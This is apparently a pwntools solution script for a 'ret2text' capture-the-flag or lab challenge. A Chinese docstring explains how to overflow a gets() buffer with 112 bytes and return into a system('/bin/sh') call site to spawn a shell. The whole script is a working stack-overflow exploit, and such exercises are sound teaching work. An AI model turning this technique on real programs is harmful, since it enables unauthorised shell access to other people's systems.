#!/usr/bin/env python3
"""ret2text：把 main 的返回地址覆盖为 secure() 中 system("/bin/sh") 的调用点。

偏移推导：
    gets 的目标缓冲区位于 ebp-0x6c，返回地址位于 ebp+4，
    因此填充长度 = 0x6c + 4 = 112。
目标地址：
    0x0804863a 是 secure() 中
        mov dword ptr [esp], 0x8048763   ; "/bin/sh"
        call system@plt
    两条指令的起点：跳到这里时 [esp] 已是 "/bin/sh" 的地址。
"""
from pwn import args, p32

from common import prove_shell, show, start, target

elf = target("ret2text")

OFFSET = 0x6C + 4
SYSTEM_CALL_SITE = 0x0804863A  # secure()+0x3d

sh = start("ret2text")
sh.recvuntil(b"anything?")

payload = b"A" * OFFSET + p32(SYSTEM_CALL_SITE)
sh.sendline(payload)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
